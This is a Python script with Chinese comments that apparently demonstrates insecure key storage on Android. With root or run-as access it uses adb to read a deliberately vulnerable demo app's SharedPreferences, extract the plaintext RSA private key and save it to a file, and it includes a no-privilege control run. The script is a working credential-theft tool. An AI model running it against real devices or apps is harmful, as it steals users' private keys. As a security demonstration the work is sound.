"""
steal_key.py — 模擬 Root / run-as 特權,從 Vuln-App 私有目錄竊取 RSA 私鑰。

威脅模型:攻擊者已具特權本機存取(模擬器 adb root,或實機 run-as debuggable)。

用法:
    python steal_key.py --pkg com.example.vuln_agent --out ../out/stolen_priv.pem
    python steal_key.py --pkg com.example.vuln_agent --no-root   # 對照:應失敗
"""
import argparse
import re
import subprocess
import sys

if hasattr(sys.stdout, "reconfigure"):  # Windows cp950 → UTF-8
    sys.stdout.reconfigure(encoding="utf-8")
    sys.stderr.reconfigure(encoding="utf-8")

# Vuln-App 的 SharedPreferences 檔名(私鑰即明文存於此)
PREF_FILE = "FlutterSharedPreferences.xml"


def adb(*args, check=True) -> subprocess.CompletedProcess:
    return subprocess.run(["adb", *args], capture_output=True, text=True, check=check)


def pull_prefs_via_runas(pkg: str) -> str:
    """非 root:用 run-as 讀 debuggable App 的 shared_prefs。"""
    r = adb("shell", f"run-as {pkg} cat shared_prefs/{PREF_FILE}", check=False)
    if r.returncode != 0 or not r.stdout:
        raise PermissionError(
            f"run-as 讀取失敗(App 未安裝、非 debuggable、或 shared_prefs 不存在):"
            f"{r.stderr.strip()}")
    return r.stdout


def pull_prefs_via_root(pkg: str) -> str:
    """root:直接讀私有目錄。"""
    adb("root", check=False)
    path = f"/data/data/{pkg}/shared_prefs/{PREF_FILE}"
    r = adb("shell", "su", "0", "cat", path, check=False)
    if r.returncode != 0 or not r.stdout:
        # 退而求其次:已 adb root 時直接 cat
        r = adb("shell", "cat", path, check=False)
    if r.returncode != 0 or not r.stdout:
        raise PermissionError(f"root 讀取失敗:{r.stderr.strip()}")
    return r.stdout


def extract_pem(prefs_xml: str) -> str:
    # SharedPreferences XML 以 &#10; 表示換行;還原成標準 PEM。
    m = re.search(r"-----BEGIN PRIVATE KEY-----.*?-----END PRIVATE KEY-----",
                  prefs_xml, re.S)
    if not m:
        raise ValueError("SharedPreferences 內找不到 PEM 私鑰")
    return m.group(0).replace("&#10;", "\n").replace("\\n", "\n")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--pkg", required=True)
    ap.add_argument("--out", default="stolen_priv.pem")
    ap.add_argument("--no-root", action="store_true", help="不提權(對照組,應失敗)")
    ap.add_argument("--root", action="store_true", help="用 adb root(模擬器)")
    args = ap.parse_args()

    try:
        if args.no_root:
            # 對照:一般 adb 直接讀私有目錄 → 應被 OS 沙箱擋下
            path = f"/data/data/{args.pkg}/shared_prefs/{PREF_FILE}"
            r = adb("shell", "cat", path, check=False)
            if r.returncode != 0:
                print("[✓ 對照成立] 無特權存取被拒,讀不到私鑰。", file=sys.stderr)
                sys.exit(1)
            prefs = r.stdout
        elif args.root:
            prefs = pull_prefs_via_root(args.pkg)
        else:
            prefs = pull_prefs_via_runas(args.pkg)

        pem = extract_pem(prefs)
        with open(args.out, "w") as f:
            f.write(pem)
        print(f"[+] 🔓 私鑰已竊取 → {args.out}")
    except (PermissionError, ValueError) as e:
        print(f"[!] 竊取失敗:{e}", file=sys.stderr)
        sys.exit(1)


if __name__ == "__main__":
    main()
